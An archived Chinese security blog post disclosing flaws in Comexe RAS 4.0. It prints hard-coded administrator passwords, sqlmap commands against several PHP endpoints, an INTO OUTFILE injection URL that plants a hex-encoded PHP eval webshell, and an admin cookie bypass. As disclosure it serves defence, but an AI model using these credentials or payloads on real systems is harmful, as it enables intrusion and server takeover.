---
title: 科迈RAS 多个安全漏洞
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/87.html
published_at: '2021-06-07'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- 代码审计
summary: 应急时碰到的一套系统，简单记录下 0x01 硬编码问题科迈RAS4.0在安装时会创建2个管理员账户RAS_admin、RASCOM，这两个账户硬编码了2组密码， 账户名 密码 RASCOM 1A2b3C4d56. RAS_admin
  R1a2b3c4d56. 这就导致如果机器开了RDP，那么可以通过这两组帐密直接登录...
license: 版权归原作者所有
content_hash: sha256:a51ade8d86317de20b334d35c3ec7e0c8df7c16d3ceba791f313409dde584520
---

> **原文标题**：科迈RAS 多个安全漏洞
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/87.html>
> **发布日期**：2021-06-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

应急时碰到的一套系统，简单记录下

# 0x01 硬编码问题

科迈RAS4.0在安装时会创建2个管理员账户`RAS_admin`、`RASCOM`，这两个账户硬编码了2组密码，

| 账户名 | 密码 |
| --- | --- |
| RASCOM | 1A2b3C4d56. |
| RAS_admin | R1a2b3c4d56. |

![image-20210607152109481](./images/01.webp)

![image-20210607154329449](./images/02.webp)

这就导致如果机器开了RDP，那么可以通过这两组帐密直接登录

# 0x02 SQL注入问题

审计的时候发现这套源码通过COM组件形式调用的SQL语句，IDA里看到均为直接拼接，没有做过滤

![image-20210607154508802](./images/03.webp)

## Server/CmxCheckBind.php

![image-20210607154911532](./images/04.webp)

`python3 sqlmap.py -u "http://10.100.100.133:8088/Server/CmxCheckBind.php?a=1&b=2&c=3&d=4&from=5" --level 5 --risk 3`

## Server/CmxBindMachine.php

![image-20210607155000257](./images/05.webp)

`python3 sqlmap.py -u "http://10.100.100.133:8088/Server/CmxBindMachine.php?m=1&b=2&a=3&c=4" --risk 3 --level 5`

## Server/CmxUserMap_1.php

![image-20210607155055612](./images/06.webp)

`python3 sqlmap.py -u "http://10.100.100.133:8088/Server/CmxUserMap_1.php?a=a&b=b&c=c"`

## Server/CmxGetLoginType.php

![image-20210607160517744](./images/07.webp)

`http://10.100.100.133:8088/Server/CmxGetLoginType.php?a=admin%27%20LIMIT%200%2C1%20INTO%20OUTFILE%20%27C%3A%2FProgram%20Files%20%28x86%29%2FComexe%2FRasMini%2Frasweb%2FApache2%2Fhtdocs%2Fsmarty-2.6.19%2FServer%2Faa.php%27%20LINES%20TERMINATED%20BY/**/0x3C3F70687020406576616C28245F504F53545B2758275D293B3F3E--%20-`

类似的地方还有很多，几乎与数据交互的地方均可注入

# 0x03 越权

`Cookie`中添加`RAS_Admin_UserInfo_UserName=admin`即可以`admin`登录

![image-20210607163152816](./images/08.webp)

![image-20210607163234110](./images/09.webp)

# 0x04 影响范围

![image-20210607163548266](https://0x20h.com/images/comexe-vul/image-20210607163548266.png)
